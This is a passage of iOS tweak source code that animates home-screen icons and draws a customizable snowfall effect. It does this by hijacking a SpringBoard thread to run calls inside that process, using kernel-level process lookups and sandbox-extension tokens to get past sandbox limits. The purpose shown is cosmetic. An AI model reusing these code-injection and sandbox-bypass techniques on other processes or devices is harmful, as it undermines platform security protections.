                                           1, 0, 0, 0) : 0;
        uint64_t selPS = rc_sell("performSelector:withObject:afterDelay:");
        uint64_t selHide = rc_sell("setHidden:");
        uint64_t selRemove = rc_sell("removeFromSuperview");
        uint64_t selKey = rc_sell("makeKeyWindow");
        uint64_t keyRestore = keyWin0 ? keyWin0 : hostWin;
        rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offDelay)}, 1, 8000);
        rc_session_call(&s, g_rcMsgSend,
            (uint64_t[]){win, selPS, selHide, yesObj, 0}, 4, 8000);
        rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offDelay)}, 1, 8000);
        rc_session_call(&s, g_rcMsgSend,
            (uint64_t[]){stage, selPS, selRemove, 0, 0}, 4, 8000);
        rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offDelay)}, 1, 8000);
        rc_session_call(&s, g_rcMsgSend,
            (uint64_t[]){keyRestore, selPS, selKey, 0, 0}, 4, 8000);
        NSLog(@"[rc] dance: cleanup armed delay=%s yes=%#llx", tbl + offDelay,
              yesObj);
    }

    // PHASE A commit: stage is still frozen (speed 0) and the window hidden;
    // committing now resolves every beginTime=0 animation to layer-local 0.
    rc_msg(&s, txCls, "commit", 0, 0, 0, 0, 0);
    rc_msg(&s, txCls, "begin", 0, 0, 0, 0, 0);
    rc_msg(&s, txCls, "setDisableActions:", 1, 1, 0, 0, 0);
    NSLog(@"[rc] dance: phase A committed");

    // T0: computed only after all slow work; 22 s margin covers the final
    // ~10 remote calls before commit.
    double T0 = (double)CACurrentMediaTime() + 22.0;
    {
        char num[48];
        snprintf(num, sizeof(num), "%.6f", T0);
        uint64_t data[10] = {0};
        memcpy(data, num, strlen(num) + 1);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + offT0}, 1, data, 10, 8000);
    }
    {
        uint64_t sl = rc_msg(&s, stage, "layer", 0, 0, 0, 0, 0);
        if (sl) {
            rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offT0)}, 1, 8000);
            rc_msg(&s, sl, "setBeginTime:", 0, 0, 0, 0, 0);
            rc_session_call(&s, strtofFn,
                (uint64_t[]){SB_STR(offOne), 0}, 2, 8000);
            rc_msg_sel(&s, sl, rc_sell("setSpeed:"), 0, 0, 0, 0, 0,
                       "setSpeed:");
        }
    }
    if (rootAnim && rootLayer) {
        rc_session_call(&s, atofFn, (uint64_t[]){SB_STR(offT0)}, 1, 8000);
        rc_msg(&s, rootAnim, "setBeginTime:", 0, 0, 0, 0, 0);
        rc_msg_sel(&s, rootLayer, rc_sell("addAnimation:forKey:"), 2, rootAnim,
                   kAnim, 0, 0, "addAnimation:forKey:");
    }
    rc_msg(&s, win, "makeKeyAndVisible", 0, 0, 0, 0, 0);
    rc_msg(&s, txCls, "commit", 0, 0, 0, 0, 0);
    NSLog(@"[rc] dance: installed, T0=%.3f now=%.3f", T0,
          (double)CACurrentMediaTime());
    rc = 0;
    goto out_sess;

out_tx:
    rc_msg(&s, txCls, "commit", 0, 0, 0, 0, 0);
out_sess:
    g_cxkSrvRun = 0;
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    return rc;
#undef SB_STR
#undef SLICE
}

int rc_run(void (^progress)(NSInteger stage))
{
    NSLog(@"[rc] BUILD v5-dance-ext8 %s %s", __DATE__, __TIME__);
    {
        NSString *mark = [NSString stringWithFormat:@"v5-dance-ext8 %s %s\n",
                                                   __DATE__, __TIME__];
        [[mark dataUsingEncoding:NSUTF8StringEncoding]
            writeToFile:[NSHomeDirectory()
                stringByAppendingPathComponent:@"Documents/probe-ver.txt"]
             atomically:YES];
    }
    int r = rc_run_icon_dance(progress);
    NSLog(@"[rc] v5-dance: rc_run finished r=%d", r);
    if (progress) progress(3);
    return r;
}

static const unsigned char kShSnowPng[628] = {
    0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a,0x00,0x00,0x00,0x0d,
    0x49,0x48,0x44,0x52,0x00,0x00,0x00,0x14,0x00,0x00,0x00,0x14,
    0x10,0x06,0x00,0x00,0x00,0xdd,0x19,0xc1,0x4e,0x00,0x00,0x00,
    0x09,0x70,0x48,0x59,0x73,0x00,0x00,0x04,0xec,0x00,0x00,0x04,
    0xec,0x01,0x8a,0x6e,0xfd,0x72,0x00,0x00,0x00,0x20,0x63,0x48,
    0x52,0x4d,0x00,0x00,0x7a,0x25,0x00,0x00,0x80,0x83,0x00,0x00,
    0xf9,0xff,0x00,0x00,0x80,0xe9,0x00,0x00,0x75,0x30,0x00,0x00,
    0xea,0x60,0x00,0x00,0x3a,0x98,0x00,0x00,0x17,0x6f,0x92,0x5f,
    0xc5,0x46,0x00,0x00,0x01,0xfa,0x49,0x44,0x41,0x54,0x78,0xda,
    0xec,0x96,0xcf,0x2b,0x04,0x61,0x18,0xc7,0xdf,0xd5,0x90,0xc2,
    0x26,0x07,0xd6,0xc1,0x12,0x27,0x25,0x49,0x48,0x29,0x1c,0xc4,
    0xda,0x83,0x83,0x1c,0x24,0x39,0x3a,0x4a,0xfe,0x02,0x27,0x67,
    0x39,0x4b,0x92,0xe4,0x20,0x27,0x07,0xe1,0xe0,0x20,0x39,0x48,
    0x0e,0x8a,0x93,0xec,0x26,0xac,0xc3,0xa6,0x6d,0x57,0x5a,0xd3,
    0xbe,0x0e,0xef,0xe7,0x55,0xcf,0x94,0xb6,0xd9,0xa5,0xf6,0x60,
    0x2e,0x9f,0xe6,0x9d,0xe7,0x7d,0xe6,0xfb,0x3e,0xbf,0x66,0x02,
    0x5a,0x6b,0xad,0xb5,0x2a,0xd9,0xab,0x4c,0x95,0xf8,0x55,0xf2,
    0x02,0x9d,0x22,0xf7,0x87,0xe1,0x08,0xec,0xf1,0x3c,0xbf,0x84,
    0x27,0x30,0xee,0xf7,0x05,0x01,0x9f,0x35,0x58,0x07,0x17,0xd8,
    0x9e,0x86,0xfd,0xf0,0x55,0x9a,0xeb,0x7a,0x78,0x0e,0x83,0x3c,
    0x58,0x83,0xc9,0xdf,0x4a,0xb1,0x15,0xb6,0xcd,0xb6,0x2e,0xc3,
    0xf2,0x27,0xc3,0xca,0x09,0xc3,0xaa,0x33,0x78,0xca,0x7a,0x14,
    0xbb,0x47,0xf6,0x75,0xe2,0x67,0xcb,0xe3,0xb7,0x68,0x81,0x8b,
    0x98,0xbb,0x86,0x15,0x08,0xad,0xd9,0x33,0xac,0xff,0x30,0x6c,
    0xba,0x86,0x57,0xac,0x13,0xa1,0x6a,0xec,0x2b,0x36,0xf0,0x93,
    0x95,0x99,0x28,0xbc,0x06,0xa9,0xb1,0x40,0x0a,0xf3,0x5d,0x22,
    0x74,0x60,0x18,0x1a,0x34,0x6c,0x26,0x72,0xa1,0x7b,0x52,0x89,
    0x7d,0x62,0xdd,0x30,0xb6,0x6a,0xf8,0xcc,0x01,0x72,0xb3,0x86,
    0x9f,0x2d,0xd8,0x87,0x7f,0xaa,0xd1,0x7c,0x11,0x1c,0x95,0x35,
    0xe6,0x6c,0x12,0x39,0x6a,0xad,0x79,0xc9,0xb0,0x6f,0xc0,0x70,
    0x6c,0xdc,0x30,0x32,0xc4,0x7a,0x1b,0x76,0x08,0x0a,0x72,0x00,
    0x67,0x5d,0xfa,0xfd,0x6e,0x32,0xdf,0x11,0xec,0x96,0xc5,0xef,
    0xcc,0x11,0x41,0x22,0x11,0x7a,0x30,0x6c,0x47,0x58,0x6f,0x88,
    0x7d,0xa4,0x5c,0x51,0x9b,0xb1,0x63,0xd8,0x81,0x9f,0x08,0x7e,
    0xa3,0xf2,0x3d,0x6a,0xa3,0xd8,0x39,0x98,0x83,0x59,0x99,0x4a,
    0xf5,0x02,0x11,0xac,0x6c,0xaa,0xed,0x3a,0x76,0x3a,0xeb,0xf1,
    0x93,0x2b,0xb6,0x06,0x99,0x63,0x9a,0x93,0xba,0xa4,0x38,0x93,
    0x94,0x35,0x76,0xbb,0x2c,0x23,0x66,0x85,0xdd,0x31,0x4e,0x12,
    0x31,0xc3,0xf7,0x5a,0xfc,0xd0,0xc5,0x9a,0x6e,0x57,0x87,0x85,
    0xce,0x41,0xdb,0x24,0x53,0x72,0x5c,0xd8,0xae,0x6c,0xec,0x90,
    0x35,0xd6,0x30,0x2c,0x23,0x96,0xd8,0x27,0xb5,0x3b,0x34,0x09,
    0x11,0x4e,0xcf,0xd3,0x24,0xad,0x08,0x65,0x1a,0xa8,0x47,0xbf,
    0x11,0x8c,0xcb,0x01,0xeb,0x4e,0x13,0x89,0x49,0x5e,0xc8,0x38,
    0xc9,0x3c,0xc8,0x1a,0xb3,0xa9,0xb4,0x11,0x4b,0xad,0x70,0xcf,
    0x41,0x5c,0x04,0xea,0x9b,0x9f,0x84,0xf9,0xfd,0x92,0x78,0x07,
    0x35,0x4d,0xe0,0x6c,0xcb,0xae,0x74,0x66,0x64,0x6d,0xd9,0x54,
    0x5a,0x41,0x2e,0x4d,0x96,0xab,0xc4,0x0e,0xc1,0xea,0xed,0xaf,
    0x3e,0x75,0x29,0xcf,0xa7,0xee,0x45,0x0a,0xd4,0x74,0xb5,0xbe,
    0x80,0x44,0x54,0xad,0xe6,0x13,0x56,0xa8,0xc0,0x7c,0x3f,0x0b,
    0xdd,0x9e,0xe7,0x94,0x80,0x3a,0xca,0x97,0xca,0xbf,0x12,0xf8,
    0xff,0x3f,0x58,0xf2,0x02,0xbf,0x06,0x00,0x78,0x71,0xbc,0xe6,
    0x28,0x83,0x22,0x8f,0x00,0x00,0x00,0x00,0x49,0x45,0x4e,0x44,
    0xae,0x42,0x60,0x82,
};

// ===========================================================================
// SnowHelper: desktop snowfall replicating Stella (com.dao.stella 1.1.5)
// Built with CAEmitterLayer/CAEmitterCell on SpringBoard's home-screen window
// layer (so it is only visible on the home screen and never blocks touches).
// ===========================================================================
static void sh_spill(rc_session *s, uint64_t setjmpFn, uint64_t dst,
                     const void *src, size_t len)
{
    int chunks = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
    for (int i = 0; i < chunks; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, (const uint8_t *)src + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(s, setjmpFn,
            (uint64_t[]){dst + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }
}

static int rc_run_snow_action(int action)
{
    int rc = -1;
    jbinfo_initialize_boot_constants();
    uint64_t proc = rc_cached_sb_proc();
    BOOL fromCache = proc != 0;
    if (!proc) proc = rc_proc_by_name("SpringBoard");
    if (!proc) { NSLog(@"[rc] snow: SpringBoard not found"); return -1; }
    uint64_t task = 0, thread = 0, tro = 0;
    uint32_t pid = 0;
    int nthreads = 0;
    for (int attempt = 0; attempt < 2; attempt++) {
        task = proc_task(proc);
        pid = rc32_safe(proc +
            (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
        uint64_t threads[16];
        nthreads = rc_task_threads2(task, threads, 16);
        thread = nthreads > 0 ? threads[0] : 0;
        tro = thread ? rc_tro_of(thread) : 0;
        NSLog(@"[rc] snow: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
              proc, task, pid, nthreads, tro);
        if (nthreads >= 1 && tro) {
            rc_store_sb_proc(proc, (int32_t)pid);
            break;
        }
        if (!fromCache) break;
        [[NSFileManager defaultManager] removeItemAtPath:rc_sb_cache_path()
                                                   error:NULL];
        fromCache = NO;
        proc = rc_proc_by_name("SpringBoard");
        if (!proc) return -1;
    }
    if (nthreads < 1 || !tro) return -1;

    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t strtofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "strtof");
    uint64_t lroundFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "lround");
    uint64_t objcGetClassFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_getClass");
    uint64_t rectWGetFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "CGRectGetWidth");
    uint64_t sbConsumeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                            "sandbox_extension_consume");
    void *sbLib = dlopen("/usr/lib/libsystem_sandbox.dylib", RTLD_NOW);
    if (!sbConsumeFn && sbLib)
        sbConsumeFn = (uint64_t)(uintptr_t)dlsym(sbLib,
                                            "sandbox_extension_consume");
    typedef const char *(*sh_issue_t)(const char *, const char *, uint32_t);
    sh_issue_t issueFn = (sh_issue_t)dlsym(RTLD_DEFAULT,
                                           "sandbox_extension_issue_file");
    if (!issueFn && sbLib)
        issueFn = (sh_issue_t)dlsym(sbLib, "sandbox_extension_issue_file");
    uint64_t cgSpaceFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "CGColorSpaceCreateDeviceRGB");
    uint64_t cgColorCreateFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "CGColorCreate");
    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    if (!g_rcMsgSend || !setjmpFn || !mallocFn || !memsetFn || !atofFn ||
        !strtofFn || !lroundFn || !objcGetClassFn || !rectWGetFn ||
        !cgSpaceFn || !cgColorCreateFn) {
        NSLog(@"[rc] snow: missing symbol");
        return -1;
    }
    if (action == 0 && (!sbConsumeFn || !issueFn)) {
        NSLog(@"[rc] snow: missing sandbox extension symbols");
        return -1;
    }

    // read UI parameters from UserDefaults
    NSUserDefaults *ud = NSUserDefaults.standardUserDefaults;
    double density = [ud objectForKey:@"snowDensity"] ?
        [ud doubleForKey:@"snowDensity"] : 10.0;
    double speed = [ud objectForKey:@"snowSpeed"] ?
        [ud doubleForKey:@"snowSpeed"] : 50.0;
    double wind = [ud objectForKey:@"snowWind"] ?
        [ud doubleForKey:@"snowWind"] : 0.0;
    NSInteger colorIdx = [ud objectForKey:@"snowColor"] ?
        [ud integerForKey:@"snowColor"] : 0;
    BOOL behind = [ud objectForKey:@"snowBehind"] ?
        [ud boolForKey:@"snowBehind"] : NO;
    BOOL dockSnow = [ud objectForKey:@"snowDock"] ?
        [ud boolForKey:@"snowDock"] : YES;
    if (density < 1) density = 1; if (density > 80) density = 80;
    if (speed < 5) speed = 5; if (speed > 100) speed = 100;
    if (wind < -80) wind = -80; if (wind > 80) wind = 80;
    if (colorIdx < 0 || colorIdx > 3) colorIdx = 0;
    double vel = -30.0 * (speed / 50.0);
    double velRange = vel * (2.0 / 3.0);
    double xAccel = wind * 1.5;
    static const double kColors[4][4] = {
        {1.0, 1.0, 1.0, 1.0},
        {0.62, 0.85, 1.0, 1.0},
        {1.0, 0.72, 0.86, 1.0},
        {1.0, 0.84, 0.45, 1.0},
    };
    double comps[4] = { kColors[colorIdx][0], kColors[colorIdx][1],
                        kColors[colorIdx][2], kColors[colorIdx][3] };

    NSString *imgPath = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/snowflake.png"];
    [[NSData dataWithBytes:kShSnowPng length:sizeof(kShSnowPng)]
        writeToFile:imgPath atomically:YES];
    char imgToken[640];
    imgToken[0] = 0;
    if (action == 0) {
        const char *tok = issueFn("com.apple.app-sandbox.read",
                                  imgPath.fileSystemRepresentation, 0);
        if (tok) snprintf(imgToken, sizeof(imgToken), "%s", tok);
        NSLog(@"[rc] snow: img token len=%zu", strlen(imgToken));
        if (!imgToken[0]) {
            NSLog(@"[rc] snow: issue extension failed");
            return -1;
        }
    }

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] snow: session start failed");
        return -1;
    }

    // planted layout
    enum { SH_BUF = 0x1400 };
    char tbl[SH_BUF];
    memset(tbl, 0, sizeof(tbl));
    size_t cur = 0;
#define SH_PUTS(str) do { size_t l_ = strlen(str) + 1; memcpy(tbl + cur, str, l_); cur += l_; } while (0)
    size_t offLine = cur;    SH_PUTS("line");
    size_t offName = cur;    SH_PUTS("snowhelper");
    size_t offClsCtrl = cur; SH_PUTS("SBIconController");
    size_t offClsLock = cur; SH_PUTS("SBLockScreenManager");
    size_t offTypeSize = cur; SH_PUTS("{CGSize=dd}");
    size_t offTypePoint = cur; SH_PUTS("{CGPoint=dd}");
    size_t offD20 = cur;     SH_PUTS("20.0");
    size_t offD5 = cur;      SH_PUTS("5.0");
    size_t offDR20 = cur;    SH_PUTS("-20.0");
    size_t offDRange = cur;  SH_PUTS("0.7853981633974483");
    size_t offDLon = cur;    SH_PUTS("0.0");
    size_t offDSpin = cur;   SH_PUTS("-0.5");
    size_t offDOne = cur;    SH_PUTS("1.0");
    size_t offDScale = cur;  SH_PUTS("0.06");
    size_t offDPi = cur;     SH_PUTS("3.141592653589793");
    size_t offDHalf = cur;   SH_PUTS("0.5");
    size_t offDN005 = cur;   SH_PUTS("-0.05");
    cur = (cur + 15) & ~(size_t)15;
    size_t offDyn = cur;     cur += 0x50;
    size_t offComp = cur;    cur += 0x50;
    size_t offCellPtr = cur; cur += 0x50;
    size_t offSize = cur;    cur += 0x50;
    size_t offPoint = cur;   cur += 0x50;
    size_t offPath = cur;    cur += 0xb0;
    size_t offToken = cur;   cur += 0x160;
#undef SH_PUTS
    if (cur > sizeof(tbl)) { NSLog(@"[rc] snow: table overflow"); goto out_sess; }
#define SBS(off) (buf + (uint64_t)(off))
    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x1000}, 1,
                                   8000);
    NSLog(@"[rc] snow: remote buf=%#llx", buf);
    if (!buf) goto out_sess;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x1000}, 3, 8000);
    sh_spill(&s, setjmpFn, buf, tbl, cur);

    uint64_t appCls = rc_nsclass("UIApplication");
    uint64_t strCls = rc_nsclass("NSString");
    uint64_t valCls = rc_nsclass("NSValue");
    uint64_t arrCls = rc_nsclass("NSArray");
    uint64_t imgCls = rc_nsclass("UIImage");
    uint64_t emCls = rc_nsclass("CAEmitterLayer");
    uint64_t cellCls = rc_nsclass("CAEmitterCell");
    if (!appCls || !strCls || !valCls || !arrCls || !imgCls || !emCls ||
        !cellCls) {
        NSLog(@"[rc] snow: class resolution failed");
        goto out_sess;
    }
    uint64_t ctrlCls = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){SBS(offClsCtrl)}, 1, 8000);
    if (!ctrlCls) { NSLog(@"[rc] snow: SBIconController missing"); goto out_sess; }

    // home screen window layer
    uint64_t ctrl = rc_msg(&s, ctrlCls, "sharedInstance", 0,0,0,0,0);
    uint64_t mgr = (ctrl && rc_responds(&s, ctrl, rc_sell("iconManager"))) ?
        rc_msg(&s, ctrl, "iconManager", 0,0,0,0,0) : 0;
    uint64_t rfc = (mgr && rc_responds(&s, mgr, rc_sell("rootFolderController"))) ?
        rc_msg(&s, mgr, "rootFolderController", 0,0,0,0,0) : 0;
    uint64_t rfv = (rfc && rc_responds(&s, rfc, rc_sell("rootFolderView"))) ?
        rc_msg(&s, rfc, "rootFolderView", 0,0,0,0,0) : 0;
    uint64_t win = (rfv && rc_responds(&s, rfv, rc_sell("window"))) ?
        rc_msg(&s, rfv, "window", 0,0,0,0,0) : 0;
    if (!win) {
        uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0,0,0,0,0);
        uint64_t wins = app ? rc_msg(&s, app, "windows", 0,0,0,0,0) : 0;
        win = wins ? rc_msg(&s, wins, "firstObject", 0,0,0,0,0) : 0;
    }
    uint64_t layer = win ? rc_msg(&s, win, "layer", 0,0,0,0,0) : 0;
    NSLog(@"[rc] snow: rfv=%#llx win=%#llx layer=%#llx", rfv, win, layer);
    if (!layer) goto out_sess;

    // remove previously installed snow layer (same SpringBoard process only)
    {
        id oldObj = [ud objectForKey:@"SHLayerAddr"];
        unsigned long long oldAddr = oldObj ?
            [oldObj unsignedLongLongValue] : 0;
        NSInteger oldPid = [ud integerForKey:@"SHPid"];
        if (oldAddr && oldPid == (NSInteger)pid) {
            rc_msg(&s, (uint64_t)oldAddr, "removeFromSuperlayer", 0,0,0,0,0);
            NSLog(@"[rc] snow: removed old layer %#llx", oldAddr);
        }
        id oldLockObj = [ud objectForKey:@"SHLockLayerAddr"];
        unsigned long long oldLockAddr = oldLockObj ?
            [oldLockObj unsignedLongLongValue] : 0;
        if (oldLockAddr && oldPid == (NSInteger)pid) {
            rc_msg(&s, (uint64_t)oldLockAddr, "removeFromSuperlayer", 0,0,0,0,0);
            NSLog(@"[rc] snow: removed old lock layer %#llx", oldLockAddr);
        }
        id oldDockObj = [ud objectForKey:@"SHDockLayerAddr"];
        unsigned long long oldDockAddr = oldDockObj ?
            [oldDockObj unsignedLongLongValue] : 0;
        if (oldDockAddr && oldPid == (NSInteger)pid) {
            rc_msg(&s, (uint64_t)oldDockAddr, "removeFromSuperlayer", 0,0,0,0,0);
            NSLog(@"[rc] snow: removed old dock layer %#llx", oldDockAddr);
        }
        [ud setObject:@(0ULL) forKey:@"SHLayerAddr"];
        [ud setObject:@(0ULL) forKey:@"SHLockLayerAddr"];
        [ud setObject:@(0ULL) forKey:@"SHDockLayerAddr"];
        [ud setInteger:0 forKey:@"SHPid"];
        [ud synchronize];
    }
    if (action == 1) {
        NSLog(@"[rc] snow: stop done");
        rc = 0;
        goto out_sess;
    }

    // screen width
    rc_msg(&s, win, "bounds", 0,0,0,0,0);
    rc_session_call(&s, rectWGetFn, NULL, 0, 8000);
    int64_t W = (int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
    if (W < 200 || W > 2000) W = 390;
    NSLog(@"[rc] snow: W=%lld density=%g speed=%g wind=%g behind=%d color=%ld",
          (long long)W, density, speed, wind, (int)behind, (long)colorIdx);

    // plant dynamic data
    {
        char pbuf[0xb0];
        memset(pbuf, 0, sizeof(pbuf));
        snprintf(pbuf, sizeof(pbuf), "%s", imgPath.fileSystemRepresentation);
        sh_spill(&s, setjmpFn, SBS(offPath), pbuf, strlen(pbuf) + 1);
    }
    sh_spill(&s, setjmpFn, SBS(offComp), comps, sizeof(comps));
    {
        size_t tl = strlen(imgToken) + 1;
        sh_spill(&s, setjmpFn, SBS(offToken), imgToken, tl);
    }

    // create CGImage of the original Stella snowflake texture
    uint64_t handle = rc_session_call(&s, sbConsumeFn,
        (uint64_t[]){SBS(offToken)}, 1, 8000);
    NSLog(@"[rc] snow: consume handle=%lld", (long long)(int64_t)handle);
    if ((int64_t)handle < 0) goto out_sess;
    uint64_t pathStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              SBS(offPath), 0, 0, 0);
    uint64_t img = 0;
    if (pathStr) {
        uint64_t tmp = rc_msg(&s, imgCls, "alloc", 0,0,0,0,0);
        img = tmp ? rc_msg(&s, tmp, "initWithContentsOfFile:", 1, pathStr,
                           0, 0, 0) : 0;
    }
    uint64_t cg = img ? rc_msg(&s, img, "CGImage", 0,0,0,0,0) : 0;
    NSLog(@"[rc] snow: img=%#llx cg=%#llx", img, cg);
    if (!cg) goto out_sess;

    // CGColor preset
    uint64_t space = rc_session_call(&s, cgSpaceFn, NULL, 0, 8000);
    uint64_t cgColor = space ? rc_session_call(&s, cgColorCreateFn,
        (uint64_t[]){space, SBS(offComp)}, 2, 8000) : 0;
    if (!cgColor) goto out_sess;

    // cell
    uint64_t cell = rc_msg(&s, cellCls, "alloc", 0,0,0,0,0);
    cell = cell ? rc_msg(&s, cell, "init", 0,0,0,0,0) : 0;
    if (!cell) goto out_sess;
    rc_msg(&s, cell, "setContents:", 1, cg, 0, 0, 0);
    rc_msg(&s, cell, "setColor:", 1, cgColor, 0, 0, 0);
#define SH_SETD(obj, sel, off) do { \
        rc_session_call(&s, atofFn, (uint64_t[]){SBS(off)}, 1, 8000); \
        rc_msg(&s, obj, sel, 0,0,0,0,0); } while (0)
#define SH_SETF(obj, sel, off) do { \
        rc_session_call(&s, strtofFn, (uint64_t[]){SBS(off), 0}, 2, 8000); \
        rc_msg(&s, obj, sel, 0,0,0,0,0); } while (0)
#define SH_DYN(fmt, val) do { \
        char nb_[48]; snprintf(nb_, sizeof(nb_), fmt, (double)(val)); \
        sh_spill(&s, setjmpFn, SBS(offDyn), nb_, strlen(nb_) + 1); \
    } while (0)
    SH_DYN("%.4f", density);
    rc_session_call(&s, strtofFn, (uint64_t[]){SBS(offDyn), 0}, 2, 8000);
    rc_msg(&s, cell, "setBirthRate:", 0,0,0,0,0);
    SH_SETF(cell, "setLifetime:", offD20);
    SH_SETF(cell, "setLifetimeRange:", offD5);
    SH_DYN("%.4f", vel);
    rc_session_call(&s, atofFn, (uint64_t[]){SBS(offDyn)}, 1, 8000);
    rc_msg(&s, cell, "setVelocity:", 0,0,0,0,0);
    SH_DYN("%.4f", velRange);
    rc_session_call(&s, atofFn, (uint64_t[]){SBS(offDyn)}, 1, 8000);
    rc_msg(&s, cell, "setVelocityRange:", 0,0,0,0,0);
    SH_SETD(cell, "setEmissionRange:", offDRange);
    SH_SETD(cell, "setEmissionLongitude:", offDLon);
    SH_SETD(cell, "setSpin:", offDSpin);
    SH_SETD(cell, "setSpinRange:", offDOne);
    SH_SETD(cell, "setScale:", offDScale);
    SH_SETD(cell, "setScaleRange:", offDPi);
    SH_SETF(cell, "setAlphaRange:", offDHalf);
    SH_SETF(cell, "setAlphaSpeed:", offDN005);
    SH_DYN("%.4f", xAccel);
    rc_session_call(&s, atofFn, (uint64_t[]){SBS(offDyn)}, 1, 8000);
    rc_msg(&s, cell, "setXAcceleration:", 0,0,0,0,0);
#undef SH_DYN
#undef SH_SETF
#undef SH_SETD
    // yAcceleration = 0
    {
        char nb_[8]; snprintf(nb_, sizeof(nb_), "0.0");
        sh_spill(&s, setjmpFn, SBS(offDyn), nb_, 4);
        rc_session_call(&s, atofFn, (uint64_t[]){SBS(offDyn)}, 1, 8000);
        rc_msg(&s, cell, "setYAcceleration:", 0,0,0,0,0);
    }

    // emitter layer
    uint64_t em = rc_msg(&s, emCls, "alloc", 0,0,0,0,0);
    em = em ? rc_msg(&s, em, "init", 0,0,0,0,0) : 0;
    if (!em) goto out_sess;
    uint64_t shapeStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                               SBS(offLine), 0, 0, 0);
    if (shapeStr) rc_msg(&s, em, "setEmitterShape:", 1, shapeStr, 0, 0, 0);
    // emitterSize = (W*0.9, 0)
    {
        double sz[2] = { (double)W * 0.9, 0.0 };
        sh_spill(&s, setjmpFn, SBS(offSize), sz, sizeof(sz));
        uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            valCls, rc_sell("valueWithBytes:objCType:"), SBS(offSize),
            SBS(offTypeSize)}, 4, 8000);
        if (v) {
            rc_session_call(&s, g_rcMsgSend,
                (uint64_t[]){v, rc_sell("sizeValue")}, 2, 8000);
            rc_session_call(&s, g_rcMsgSend,
                (uint64_t[]){em, rc_sell("setEmitterSize:")}, 2, 8000);
        }
    }
    // emitterPosition = (W*0.5, 0)
    {
        double pt[2] = { (double)W * 0.5, 0.0 };
        sh_spill(&s, setjmpFn, SBS(offPoint), pt, sizeof(pt));
        uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            valCls, rc_sell("valueWithBytes:objCType:"), SBS(offPoint),
            SBS(offTypePoint)}, 4, 8000);
        if (v) {
            rc_session_call(&s, g_rcMsgSend,
                (uint64_t[]){v, rc_sell("pointValue")}, 2, 8000);
            rc_session_call(&s, g_rcMsgSend,
                (uint64_t[]){em, rc_sell("setEmitterPosition:")}, 2, 8000);
        }
    }
    // emitterCells = [cell]
    uint64_t cellArr = 0;
    {
        sh_spill(&s, setjmpFn, SBS(offCellPtr), &cell, sizeof(cell));
        cellArr = rc_msg(&s, arrCls, "alloc", 0,0,0,0,0);
        if (cellArr) cellArr = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            cellArr, rc_sell("initWithObjects:count:"), SBS(offCellPtr), 1},
            4, 8000);
        if (!cellArr)
            cellArr = rc_msg(&s, arrCls, "arrayWithObject:", 1, cell, 0,0,0);
        if (cellArr) rc_msg(&s, em, "setEmitterCells:", 1, cellArr, 0, 0, 0);
    }
    uint64_t nameStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              SBS(offName), 0, 0, 0);
    if (nameStr) rc_msg(&s, em, "setName:", 1, nameStr, 0, 0, 0);
    if (behind)
        rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
            layer, rc_sell("insertSublayer:atIndex:"), em, 0}, 4, 8000);
    else
        rc_msg(&s, layer, "addSublayer:", 1, em, 0, 0, 0);
    [ud setObject:@((unsigned long long)em) forKey:@"SHLayerAddr"];
    [ud setInteger:(NSInteger)pid forKey:@"SHPid"];
    [ud synchronize];
    NSLog(@"[rc] snow: installed emitter=%#llx behind=%d", em, (int)behind);

    // lock screen emitter (Stella also snows on the lock screen)
    {
        uint64_t lockCls = rc_session_call(&s, objcGetClassFn,
            (uint64_t[]){SBS(offClsLock)}, 1, 8000);
        uint64_t lsm = 0, lsvc = 0, lview = 0, lwin = 0, llayer = 0;
        if (lockCls && rc_responds(&s, lockCls, rc_sell("sharedInstance")))
            lsm = rc_msg(&s, lockCls, "sharedInstance", 0,0,0,0,0);
